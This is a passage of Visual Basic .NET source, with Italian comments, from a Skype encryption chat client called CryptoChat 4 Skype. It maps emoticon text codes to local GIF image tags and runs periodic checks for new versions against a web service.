        Testo = ReplaceTesto(Testo, "(think)", "0138-thinking.gif")

        If (Testo.Contains(":?")) Then _
        Testo = ReplaceTesto(Testo, ":?", "0138-thinking.gif")

        If (Testo.Contains(":-?")) Then _
        Testo = ReplaceTesto(Testo, ":-?", "0138-thinking.gif")

        If (Testo.Contains(":=?")) Then _
        Testo = ReplaceTesto(Testo, ":=?", "0138-thinking.gif")


        ' (bow)
        '**********************************
        If (Testo.Contains("(bow)")) Then _
        Testo = ReplaceTesto(Testo, "(bow)", "0139-1-bow.gif")


        ' (yes)
        '**********************************
        If (Testo.Contains("(yes)")) Then _
        Testo = ReplaceTesto(Testo, "(yes)", "0139-yes.gif")

        If (Testo.Contains("(y)")) Then _
        Testo = ReplaceTesto(Testo, "(y)", "0139-yes.gif")

        If (Testo.Contains("(Y)")) Then _
        Testo = ReplaceTesto(Testo, "(Y)", "0139-yes.gif")

        If (Testo.Contains("(ok)")) Then _
        Testo = ReplaceTesto(Testo, "(ok)", "0139-yes.gif")


        ' (no)
        '**********************************
        If (Testo.Contains("(no)")) Then _
        Testo = ReplaceTesto(Testo, "(no)", "0140-no.gif")

        If (Testo.Contains("(n)")) Then _
        Testo = ReplaceTesto(Testo, "(n)", "0140-no.gif")

        If (Testo.Contains("(N)")) Then _
        Testo = ReplaceTesto(Testo, "(N)", "0140-no.gif")


        ' (handshake)
        '**********************************
        If (Testo.Contains("(handshake)")) Then _
        Testo = ReplaceTesto(Testo, "(handshake)", "0141-handshake.gif")


        ' (skype)
        '**********************************
        If (Testo.Contains("(skype)")) Then _
        Testo = ReplaceTesto(Testo, "(skype)", "0142-skype.gif")

        If (Testo.Contains("(ss)")) Then _
        Testo = ReplaceTesto(Testo, "(ss)", "0142-skype.gif")


        ' (heart)
        '**********************************
        If (Testo.Contains("(heart)")) Then _
        Testo = ReplaceTesto(Testo, "(heart)", "0143-heart.gif")

        If (Testo.Contains("(h)")) Then _
        Testo = ReplaceTesto(Testo, "(h)", "0143-heart.gif")

        If (Testo.Contains("(H)")) Then _
        Testo = ReplaceTesto(Testo, "(H)", "0143-heart.gif")

        If (Testo.Contains("(I)")) Then _
        Testo = ReplaceTesto(Testo, "(I)", "0143-heart.gif")

        If (Testo.Contains("(L)")) Then _
        Testo = ReplaceTesto(Testo, "(L)", "0143-heart.gif")


        ' (brokenheart)
        '**********************************
        If (Testo.Contains("(brokenheart)")) Then _
        Testo = ReplaceTesto(Testo, "(brokenheart)", "0144-brokenheart.gif")

        If (Testo.Contains("(u)")) Then _
        Testo = ReplaceTesto(Testo, "(u)", "0144-brokenheart.gif")

        If (Testo.Contains("(U)")) Then _
        Testo = ReplaceTesto(Testo, "(U)", "0144-brokenheart.gif")


        ' (mail)
        '**********************************
        If (Testo.Contains("(mail)")) Then _
        Testo = ReplaceTesto(Testo, "(mail)", "0145-mail.gif")

        If (Testo.Contains("(e)")) Then _
        Testo = ReplaceTesto(Testo, "(e)", "0145-mail.gif")

        If (Testo.Contains("(m)")) Then _
        Testo = ReplaceTesto(Testo, "(m)", "0145-mail.gif")
       

        ' (flower)
        '**********************************
        If (Testo.Contains("(flower)")) Then _
        Testo = ReplaceTesto(Testo, "(flower)", "0146-flower.gif")

        If (Testo.Contains("(f)")) Then _
        Testo = ReplaceTesto(Testo, "(f)", "0146-flower.gif")

        If (Testo.Contains("(F)")) Then _
        Testo = ReplaceTesto(Testo, "(F)", "0146-flower.gif")


        ' (rain)
        '**********************************
        If (Testo.Contains("(rain)")) Then _
        Testo = ReplaceTesto(Testo, "(rain)", "0147-rain.gif")

        If (Testo.Contains("(st)")) Then _
        Testo = ReplaceTesto(Testo, "(st)", "0147-rain.gif")

        If (Testo.Contains("(london)")) Then _
        Testo = ReplaceTesto(Testo, "(london)", "0147-rain.gif")


        ' (sun)
        '**********************************
        If (Testo.Contains("(sun)")) Then _
        Testo = ReplaceTesto(Testo, "(sun)", "0148-sun.gif")


        ' (time)
        '**********************************
        If (Testo.Contains("(time)")) Then _
        Testo = ReplaceTesto(Testo, "(time)", "0149-time.gif")

        If (Testo.Contains("(o)")) Then _
        Testo = ReplaceTesto(Testo, "(o)", "0149-time.gif")
       
        If (Testo.Contains("(O)")) Then _
        Testo = ReplaceTesto(Testo, "(O)", "0149-time.gif")


        ' (music)
        '**********************************
        If (Testo.Contains("(music)")) Then _
        Testo = ReplaceTesto(Testo, "(music)", "0150-music.gif")


        ' (movie)
        '**********************************
        If (Testo.Contains("(movie)")) Then _
        Testo = ReplaceTesto(Testo, "(movie)", "0151-movie.gif")

        If (Testo.Contains("(~)")) Then _
        Testo = ReplaceTesto(Testo, "(~)", "0151-movie.gif")

        If (Testo.Contains("(film)")) Then _
        Testo = ReplaceTesto(Testo, "(film)", "0151-movie.gif")


        ' (phone)
        '**********************************
        If (Testo.Contains("(phone)")) Then _
        Testo = ReplaceTesto(Testo, "(phone)", "0152-phone.gif")

        If (Testo.Contains("(mp)")) Then _
        Testo = ReplaceTesto(Testo, "(mp)", "0152-phone.gif")

        If (Testo.Contains("(ph)")) Then _
        Testo = ReplaceTesto(Testo, "(ph)", "0152-phone.gif")


        ' (coffee)
        '**********************************
        If (Testo.Contains("(coffee)")) Then _
        Testo = ReplaceTesto(Testo, "(coffee)", "0152-phone.gif")


        ' (pizza)
        '**********************************
        If (Testo.Contains("(pizza)")) Then _
        Testo = ReplaceTesto(Testo, "(pizza)", "0154-pizza.gif")

        If (Testo.Contains("(pi)")) Then _
        Testo = ReplaceTesto(Testo, "(pi)", "0154-pizza.gif")


        ' (cash)
        '**********************************
        If (Testo.Contains("(cash)")) Then _
        Testo = ReplaceTesto(Testo, "(cash)", "0155-cash.gif")

        If (Testo.Contains("(mo)")) Then _
        Testo = ReplaceTesto(Testo, "(mo)", "0155-cash.gif")

        If (Testo.Contains("($)")) Then _
        Testo = ReplaceTesto(Testo, "($)", "0155-cash.gif")


        ' (flex)
        '**********************************
        If (Testo.Contains("(muscle)")) Then _
        Testo = ReplaceTesto(Testo, "(muscle)", "0156-muscle.gif")

        If (Testo.Contains("(flex)")) Then _
        Testo = ReplaceTesto(Testo, "(flex)", "0156-muscle.gif")


        ' (cake)
        '**********************************
        If (Testo.Contains("(cake)")) Then _
        Testo = ReplaceTesto(Testo, "(cake)", "0157-cake.gif")

        If (Testo.Contains("(^)")) Then _
        Testo = ReplaceTesto(Testo, "(^)", "0157-cake.gif")


        ' (beer)
        '**********************************
        If (Testo.Contains("(beer)")) Then _
        Testo = ReplaceTesto(Testo, "(beer)", "0158-beer.gif")


        ' (drink)
        '**********************************
        If (Testo.Contains("(drink)")) Then _
        Testo = ReplaceTesto(Testo, "(drink)", "0159-drink.gif")

        If (Testo.Contains("(d)")) Then _
        Testo = ReplaceTesto(Testo, "(d)", "0159-drink.gif")

        If (Testo.Contains("(D)")) Then _
        Testo = ReplaceTesto(Testo, "(D)", "0159-drink.gif")


        ' (dance)
        '**********************************
        If (Testo.Contains("(dance)")) Then _
        Testo = ReplaceTesto(Testo, "(dance)", "0160-dance.gif")

        If (Testo.Contains("\o/")) Then _
       Testo = ReplaceTesto(Testo, "\o/", "0160-dance.gif")

        If (Testo.Contains("\:D/")) Then _
        Testo = ReplaceTesto(Testo, "\:D/", "0160-dance.gif")

        If (Testo.Contains("\:d/")) Then _
        Testo = ReplaceTesto(Testo, "\:d/", "0160-dance.gif")


        ' (ninja)
        '**********************************
        If (Testo.Contains("(ninja)")) Then _
        Testo = ReplaceTesto(Testo, "(ninja)", "0161-ninja.gif")


        ' (star)
        '**********************************
        If (Testo.Contains("(star)")) Then _
        Testo = ReplaceTesto(Testo, "(star)", "0162-star.gif")

        If (Testo.Contains("(*)")) Then _
        Testo = ReplaceTesto(Testo, "(*)", "0162-star.gif")


        ' (mooning)
        '**********************************
        If (Testo.Contains("(mooning)")) Then _
        Testo = ReplaceTesto(Testo, "(mooning)", "0163-mooning.gif")


        ' (finger)
        '**********************************
        If (Testo.Contains("(finger)")) Then _
        Testo = ReplaceTesto(Testo, "(finger)", "0164-middlefinger.gif")


        ' (bandit)
        '**********************************
        If (Testo.Contains("(bandit)")) Then _
        Testo = ReplaceTesto(Testo, "(bandit)", "0165-bandit.gif")


        ' (drunk)
        '**********************************
        If (Testo.Contains("(drunk)")) Then _
        Testo = ReplaceTesto(Testo, "(drunk)", "0166-drunk.gif")


        ' (smoke)
        '**********************************
        If (Testo.Contains("(smoke)")) Then _
        Testo = ReplaceTesto(Testo, "(smoke)", "0167-smoke.gif")

        If (Testo.Contains("(smoking)")) Then _
        Testo = ReplaceTesto(Testo, "(smoking)", "0167-smoke.gif")

        If (Testo.Contains("(ci)")) Then _
        Testo = ReplaceTesto(Testo, "(ci)", "0167-smoke.gif")


        ' (toivo)
        '**********************************
        If (Testo.Contains("(toivo)")) Then _
        Testo = ReplaceTesto(Testo, "(toivo)", "0168-toivo.gif")


        ' (rock)
        '**********************************
        If (Testo.Contains("(rock)")) Then _
        Testo = ReplaceTesto(Testo, "(rock)", "0169-rock.gif")


        ' (headbang)
        '**********************************
        If (Testo.Contains("(headbang)")) Then _
        Testo = ReplaceTesto(Testo, "(headbang)", "0170-headbang.gif")

        If (Testo.Contains("(banghead)")) Then _
        Testo = ReplaceTesto(Testo, "(banghead)", "0170-headbang.gif")






        '**********************************
        ' QUI INIZIANO LE ICONE DI CRYPTO
        '**********************************

        ' *crypto0*
        '**********************************
        If (Testo.Contains("*crypto0*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto0*", "0100-crypto.gif")

        ' *crypto1*
        '**********************************
        If (Testo.Contains("*crypto1*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto1*", "0101.gif")

        ' *crypto2*
        '**********************************
        If (Testo.Contains("*crypto2*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto2*", "0102.gif")

        ' *crypto3*
        '**********************************
        If (Testo.Contains("*crypto3*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto3*", "0103.gif")

        ' *crypto4*
        '**********************************
        If (Testo.Contains("*crypto4*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto4*", "0104.gif")


        ' *crypto5*
        '**********************************
        If (Testo.Contains("*crypto5*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto5*", "0105.gif")

        ' *crypto6*
        '**********************************
        If (Testo.Contains("*crypto6*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto6*", "0106.gif")

        ' *crypto7*
        '**********************************
        If (Testo.Contains("*crypto7*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto7*", "0107.gif")

        ' *crypto8*
        '**********************************
        If (Testo.Contains("*crypto8*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto8*", "0108.gif")

        ' *crypto9*
        '**********************************
        If (Testo.Contains("*crypto9*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto9*", "0109.gif")

        ' *crypto10*
        '**********************************
        If (Testo.Contains("*crypto10*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto10*", "0110.gif")

        ' *crypto11*
        '**********************************
        If (Testo.Contains("*crypto11*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto11*", "0111.gif")

        ' *crypto12*
        '**********************************
        If (Testo.Contains("*crypto12*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto12*", "0112.gif")

        ' *crypto13*
        '**********************************
        If (Testo.Contains("*crypto13*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto13*", "0113.gif")

        ' *crypto14*
        '**********************************
        If (Testo.Contains("*crypto14*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto14*", "0114.gif")

        ' *crypto15*
        '**********************************
        If (Testo.Contains("*crypto15*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto15*", "0115.gif")

        ' *crypto16*
        '**********************************
        If (Testo.Contains("*crypto16*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto16*", "0116.gif")

        ' *crypto17*
        '**********************************
        If (Testo.Contains("*crypto17*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto17*", "0117.gif")

        ' *crypto18*
        '**********************************
        If (Testo.Contains("*crypto18*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto18*", "0118.gif")

        ' *crypto19*
        '**********************************
        If (Testo.Contains("*crypto19*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto19*", "0119.gif")

        ' *crypto20*
        '**********************************
        If (Testo.Contains("*crypto20*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto20*", "0120.gif")



        ' <REMOVED: hidden emoticons with photos of people>





        ' *crypto21*
        '**********************************
        If (Testo.Contains("*crypto21*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto21*", "0124.gif")

        ' *crypto22*
        '**********************************
        If (Testo.Contains("*crypto22*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto22*", "0125.gif")

        ' *crypto23*
        '**********************************
        If (Testo.Contains("*crypto23*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto23*", "0126.gif")

        ' *crypto24*
        '**********************************
        If (Testo.Contains("*crypto24*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto24*", "0127.gif")

        ' *crypto25*
        '**********************************
        If (Testo.Contains("*crypto25*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto25*", "0128.gif")

        ' *crypto26*
        '**********************************
        If (Testo.Contains("*crypto26*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto26*", "0129.gif")

        ' *crypto27*
        '**********************************
        If (Testo.Contains("*crypto27*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto27*", "0130.gif")

        ' *crypto28*
        '**********************************
        If (Testo.Contains("*crypto28*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto28*", "0131.gif")

        ' *crypto29*
        '**********************************
        If (Testo.Contains("*crypto29*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto29*", "0132.gif")

        ' *crypto30*
        '**********************************
        If (Testo.Contains("*crypto30*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto30*", "0133.gif")

        ' *crypto31*
        '**********************************
        If (Testo.Contains("*crypto31*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto31*", "0134.gif")

        ' *crypto32*
        '**********************************
        If (Testo.Contains("*crypto32*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto32*", "0135.gif")

        ' *crypto33*
        '**********************************
        If (Testo.Contains("*crypto33*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto33*", "0136.gif")

        ' *crypto34*
        '**********************************
        If (Testo.Contains("*crypto34*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto34*", "0137.gif")

        ' *crypto35*
        '**********************************
        If (Testo.Contains("*crypto35*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto35*", "0138.gif")

        ' *crypto36*
        '**********************************
        If (Testo.Contains("*crypto36*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto36*", "0139.gif")

        ' *crypto37*
        '**********************************
        If (Testo.Contains("*crypto37*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto37*", "0140.gif")

        ' *crypto38*
        '**********************************
        If (Testo.Contains("*crypto38*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto38*", "0141.gif")

        ' *crypto39*
        '**********************************
        If (Testo.Contains("*crypto39*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto39*", "0142.gif")

        ' *crypto40*
        '**********************************
        If (Testo.Contains("*crypto40*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto40*", "0143.gif")


        ' DA VERSIONE 1.0.0.4
        '************************
        ' *crypto41*
        '**********************************
        If (Testo.Contains("*crypto41*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto41*", "0148.gif")

        ' *crypto42*
        '**********************************
        If (Testo.Contains("*crypto42*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto42*", "0149.gif")

        ' *crypto43*
        '**********************************
        If (Testo.Contains("*crypto43*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto43*", "0150.gif")

        ' *crypto44*
        '**********************************
        If (Testo.Contains("*crypto44*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto44*", "0151.gif")

        ' *crypto45*
        '**********************************
        If (Testo.Contains("*crypto45*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto45*", "0152.gif")

        ' *crypto46*
        '**********************************
        If (Testo.Contains("*crypto46*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto46*", "0153.gif")

        ' *crypto47*
        '**********************************
        If (Testo.Contains("*crypto47*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto47*", "0154.gif")

        ' *crypto48*
        '**********************************
        If (Testo.Contains("*crypto48*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto48*", "0155.gif")

        ' *crypto49*
        '**********************************
        If (Testo.Contains("*crypto49*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto49*", "0156.gif")

        ' *crypto50*
        '**********************************
        If (Testo.Contains("*crypto50*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto50*", "0157.gif")

        ' *crypto51*
        '**********************************
        If (Testo.Contains("*crypto51*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto51*", "0158.gif")

        ' *crypto52*
        '**********************************
        If (Testo.Contains("*crypto52*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto52*", "0159.gif")

        ' *crypto53*
        '**********************************
        If (Testo.Contains("*crypto53*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto53*", "0160.gif")

        ' *crypto54*
        '**********************************
        If (Testo.Contains("*crypto54*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto54*", "0161.gif")

        ' *crypto55*
        '**********************************
        If (Testo.Contains("*crypto55*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto55*", "0162.gif")

        ' *crypto56*
        '**********************************
        If (Testo.Contains("*crypto56*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto56*", "0163.gif")

        ' *crypto57*
        '**********************************
        If (Testo.Contains("*crypto57*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto57*", "0164.gif")

        ' *crypto58*
        '**********************************
        If (Testo.Contains("*crypto58*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto58*", "0165.gif")

        ' *crypto59*
        '**********************************
        If (Testo.Contains("*crypto59*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto59*", "0166.gif")

        ' *crypto60*
        '**********************************
        If (Testo.Contains("*crypto60*")) Then _
        Testo = ReplaceTestoCrypto(Testo, "*crypto60*", "0167.gif")






        ' RITORNA IL TESTO MODIFICATO
        '****************************
        Return Testo




    End Function

    Public Function ReplaceTesto(ByVal Testo As String, ByVal AliasEmoticons As String, ByVal NomeImmagineEmoticons As String) As String


        ' RITORNA IL TESTO CON AL POSTO DELL'ALIAS IL TAG IMMAGINE HTML
        '***************************************************************
        Return Replace(Testo, AliasEmoticons, _
          "<img src='" & Application.StartupPath & _
          "\SkypeEmoticons\" & NomeImmagineEmoticons & "' width='19' height='19' alt='' border='0' align=''/>")


    End Function

    Public Function ReplaceTestoCrypto(ByVal Testo As String, ByVal AliasEmoticons As String, ByVal NomeImmagineEmoticons As String) As String


        ' RITORNA IL TESTO CON AL POSTO DELL'ALIAS IL TAG IMMAGINE HTML
        '***************************************************************
        Return Replace(Testo, AliasEmoticons, _
          "<img src='" & Application.StartupPath & _
          "\CryptoEmoticons\" & NomeImmagineEmoticons & "' width='50' height='50' alt='' border='0' align=''/>")


    End Function
    Private Sub frmMain_Resize(ByVal sender As Object, ByVal e As System.EventArgs) Handles Me.Resize





        'If Me.WindowState <> FormWindowState.Minimized Then


        '    '' da abilitare se non attivo 
        '    'Try

        '    '    WebBrowser1.Refresh()

        '    'Catch ex As Exception

        '    'End Try

        'End If








    End Sub

    Private Sub WebBrowser1_ProgressChanged(ByVal sender As Object, ByVal e As System.Windows.Forms.WebBrowserProgressChangedEventArgs) Handles WebBrowser1.ProgressChanged


        '' DA RIABILITARE SE SI VUOLE USARE WEBROWSER.DOCUMENT
        ''****************************************************
        'If Me.WindowState = FormWindowState.Minimized Then


        'Else

        '    ' QUI PORTA IL CURSORE IN FONDO al WebBrowser1
        '    '**********************************************

        '    '(QUESTO DA ABILITARE SE USIAMO WEBROWSER.DOCUMENT)
        '    WebBrowser1.Document.Body.ScrollTop = WebBrowser1.Document.Body.ScrollTop + 50000 'ScrollIntoView(True)


        '    'WebBrowser1.Focus()
        '    'SendKeys.SendWait("{END}")
        '    'SendKeys.SendWait("{END}")
        '    txtSendMessage.Focus()


        'End If



    End Sub

    Private Sub ChekNewVersionToolStripMenuItem_Click(ByVal sender As System.Object, ByVal e As System.EventArgs) Handles ChekNewVersionToolStripMenuItem.Click



        ' CONTROLLA VERSIONE CON BWCONTROLLAVERSIONE
        '*******************************************
        BWControllaVersione.RunWorkerAsync()
        Exit Sub



        '' VECCHIA ROUTINE SENZA BWCONTROLLAVERSIONE
        ''*********************************************
        'Try

        '    Me.Refresh()

        '    ' cursore clessidra
        '    Me.Cursor = System.Windows.Forms.Cursors.WaitCursor



        '    ' QUI IL CODICE CHE CONTROLLA SE ESISTE NUOVA VERSIONE
        '    ' E SE ESISTE RIAVVIA IL PROGRAMMA PER L'AGGIONAMENTO
        '    '*****************************************************

        '    ' CHIAMA METODO WEBSERVICE CHE RESTITUISCE L'ULTIMA VERSIONE
        '    ' PUBBLICATA SUL SERVER
        '    '**************************************************
        '    Dim VersioneServer As String


        '    ' funzione che controlla se il valore di IE nel registro
        '    ' è cambiato: serve se ad ex un utente prima è sotto rete
        '    ' con proxy e poi va a casa con portatile dove non ce l'ha:
        '    ' il programma così riprende a funzionare in automatico
        '    '********************************************
        '    ProxyAbilitato = ControllaProxyAbilitato()



        '    Dim objWebServiceDLL As New LFWebServices.LFSoftwareMonitor.ScriviDatiSoftwareRemoti

        '    VersioneServer = objWebServiceDLL.RestituisceUltimaVersionePubblicataClickOnce( _
        '    "D:\www\softandarts\LFCryptoChat4WebSite\skype\Download\clickonceversion.txt", _
        '    ProxyAbilitato, _
        '    ProxyUser, _
        '    ProxyPassword, _
        '    ProxyDominio, _
        '    ProxyHost, _
        '    ProxyPorta)


        '    If VersioneServer = "ERRORE!" Then

        '        ' cursore di default
        '        Me.Cursor = System.Windows.Forms.Cursors.Default

        '        MsgBox("The Server is unreachable: please test your internet connection or try later (for send keys save it with the plane icon in toolbar and send it with default e-mail program (ex.Outlook). Thanks !", MsgBoxStyle.Critical)

        '        Exit Sub

        '    End If


        '    ' cursore di default
        '    Me.Cursor = System.Windows.Forms.Cursors.Default



        '    ' ANALIZZA LA VERSIONE DEL SERVER CONFRONTANDOLA CON QUELLA DEL CLIENT
        '    '*******************************************************************
        '    If My.Application.Info.Version.ToString < VersioneServer Then


        '        Dim msg As String
        '        Dim title As String
        '        Dim style As MsgBoxStyle
        '        Dim response As MsgBoxResult
        '        msg = "A new version of CryptoChat 4 Skype has been released (" & _
        '        VersioneServer & "): Do you want to install it ?"   ' Define message.
        '        style = MsgBoxStyle.DefaultButton2 Or _
        '           MsgBoxStyle.Question Or MsgBoxStyle.YesNo
        '        title = "Confirm Message"   ' Define title.
        '        ' Display message.
        '        response = MsgBox(msg, style, title)


        '        If response = MsgBoxResult.Yes Then   ' User chose Yes.


        '            ' QUI APRE LA FIN DEL BROWSER SU IL BLOG
        '            ' CON LE ULTIME NOVITA' IN BELLA VISTA
        '            '******************************************
        '            Try

        '                ' avvia il brownser sul rispettivo link
        '                System.Diagnostics.Process.Start("http://www.cryptochat4.com/skype/blog")

        '            Catch ex1 As Exception

        '            End Try



        '            Try

        '                ' blocca tutti i task separati
        '                BackgroundWorkerAggiornaUsersOnLine.CancelAsync()
        '                BWLoginWebServices.CancelAsync()

        '                'BWCopiaServerNuoveChiavi.CancelAsync()

        '                BWEsce.CancelAsync()

        '            Catch ex As Exception

        '            End Try


        '            Me.Visible = False
        '            NotifyIcon1.Visible = False


        '            Try

        '                'MsgBox("Esce")



        '                Call Esce()


        '                ' DA IL FOCUS A SKYPE PER FARE REFRESH COM
        '                '*********************************************
        '                m_skype.SendCommand(m_skype.Command(0, "FOCUS", "", False))


        '                m_skype = Nothing
        '                userLogged = Nothing

        '                AxSkypeContactList1.Dispose()

        '                Try
        '                    Shell(Application.StartupPath & "\LFCryptoChat4SkypePM.exe", AppWinStyle.NormalFocus, False)

        '                Catch ex As Exception

        '                End Try

        '                'End


        '                ' AMMAZZA IL PROCESSO ALLA BRUTTA ....
        '                '*********************************************
        '                ' UNICO MODO PER DISCONNETTERE IL COM SUBITO !
        '                '*********************************************
        '                Try
        '                    Dim processes() As System.Diagnostics.Process = _
        '                    System.Diagnostics.Process.GetProcessesByName( _
        '                    "LFCryptoChat4Skype")

        '                    ' ammazzo il processo
        '                    processes(0).Kill()

        '                Catch ex2 As Exception
        '                    MsgBox(ex2.ToString)
        '                End Try



        '            Catch ex As Exception

        '                'MsgBox("errore")


        '                ' DA IL FOCUS A SKYPE PER FARE REFRESH COM
        '                '*********************************************
        '                m_skype.SendCommand(m_skype.Command(0, "FOCUS", "", False))


        '                m_skype = Nothing
        '                userLogged = Nothing

        '                AxSkypeContactList1.Dispose()

        '                Try
        '                    Shell(Application.StartupPath & "\LFCryptoChat4SkypePM.exe", AppWinStyle.NormalFocus, False)

        '                Catch ex1 As Exception

        '                End Try

        '                'End

        '                ' AMMAZZA IL PROCESSO ALLA BRUTTA ....
        '                '*********************************************
        '                ' UNICO MODO PER DISCONNETTERE IL COM SUBITO !
        '                '*********************************************
        '                Try
        '                    Dim processes() As System.Diagnostics.Process = _
        '                    System.Diagnostics.Process.GetProcessesByName( _
        '                    "LFCryptoChat4Skype")

        '                    ' ammazzo il processo
        '                    processes(0).Kill()

        '                Catch ex2 As Exception
        '                    MsgBox(ex2.ToString)
        '                End Try


        '            End Try

        '            'Application.Restart()


        '        End If



        '    Else

        '        MsgBox("Your version of CryptoChat 4 Skype (" & _
        '        My.Application.Info.Version.ToString & ") is updated !", MsgBoxStyle.Information)

        '    End If

        'Catch ex As Exception


        '    ' cursore di default
        '    Me.Cursor = System.Windows.Forms.Cursors.Default


        'End Try






    End Sub

    Private Sub lnkMessage_LinkClicked(ByVal sender As System.Object, ByVal e As System.Windows.Forms.LinkLabelLinkClickedEventArgs) Handles lnkMessage.LinkClicked


        ' disabilita l'hyperlink per evitare di cliccarlo 2 volte
        ' e dare errore sul background worker
        lnkMessage.Enabled = False


        ChekNewVersionToolStripMenuItem_Click(Me, e)



    End Sub

    Private Sub TimerCheckVersion_Elapsed(ByVal sender As System.Object, ByVal e As System.Timers.ElapsedEventArgs) Handles TimerCheckVersion.Elapsed



        'MsgBox("Timer Check Version")


        If NuovaVersione = True Then

            'MsgBox("stop")

            TimerCheckVersion.Stop()
            Exit Sub


        Else



            Try


                ' QUI IL CODICE CHE CONTROLLA SE ESISTE NUOVA VERSIONE


                ' CHIAMA METODO WEBSERVICE CHE RESTITUISCE L'ULTIMA VERSIONE
                ' PUBBLICATA SUL SERVER
                '**************************************************
                Dim VersioneServer As String

                ' funzione che controlla se il valore di IE nel registro
                ' è cambiato: serve se ad ex un utente prima è sotto rete
                ' con proxy e poi va a casa con portatile dove non ce l'ha:
                ' il programma così riprende a funzionare in automatico
                '********************************************
                ProxyAbilitato = ControllaProxyAbilitato()


                Dim objWebServiceDLL As New LFWebServices.LFSoftwareMonitor.ScriviDatiSoftwareRemoti

                VersioneServer = objWebServiceDLL.RestituisceUltimaVersionePubblicataAutoupgrade( _
                "D:\www\softandarts\" & Replace(locationman_PATH, "/", "\") & "autoupgradeversion.txt", _
                ProxyAbilitato, _
                ProxyUser, _
                ProxyPassword, _
                ProxyDominio, _
                ProxyHost, _
                ProxyPorta)


                If VersioneServer = "ERRORE!" Then

                    'MsgBox("errore")
                    TimerCheckVersion.Start()
                    Exit Sub

                End If



                ' ANALIZZA LA VERSIONE DEL SERVER CONFRONTANDOLA CON QUELLA DEL CLIENT
                '*******************************************************************
                If My.Application.Info.Version.ToString < VersioneServer Then


                    ' var globale per non fare + controllare versione
                    NuovaVersione = True

                    ' visualizza il messaggio per utente
                    lnkMessage.Visible = True

                    ' PARTE il timer che fa il flash della icona
                    TimerFlashNotifyIcon.Start()


                    'MsgBox("ok")

                Else

                    'MsgBox("versione già ok" & " " & _
                    'My.Application.Info.Version.ToString & _
                    '" " & VersioneServer)

                    TimerCheckVersion.Start()
                    Exit Sub


                End If

            Catch ex As Exception

                'MsgBox("errore catch")

                TimerCheckVersion.Start()
                Exit Sub


            End Try



        End If



    End Sub

    Private Sub TimerLoginSkype_Elapsed(ByVal sender As System.Object, ByVal e As System.Timers.ElapsedEventArgs) Handles TimerLoginSkype.Elapsed


        'MsgBox("TimerLoginSkype")

        TimerLoginSkype.Stop()


        'lblMessage.Text = "Refresh Skype contacts ..."


        ' se non siamo riusciti a loggarci , continua all'infinito
        If LoginEffettuato = False Then


            ' se mi sto riloggando non nascondo la finestra
            '***********************************************
            If MiStoRiloggando = True Then

            Else

                ' setta l'opacita = a zero
                Me.Opacity = 0

            End If


            ' setta il testo della finestra con la versione corrente
            Me.Text = "CryptoChat 4 Skype " & My.Application.Info.Version.ToString & _
            " (x86 - x64) - Asymmetric Cryptography 1024 bits - ID: Waiting ..."


            '' la ingrandisce
            'Me.Width = 583
            'Me.Height = 550

            '' la ingrandisce
            'Me.Width = 630
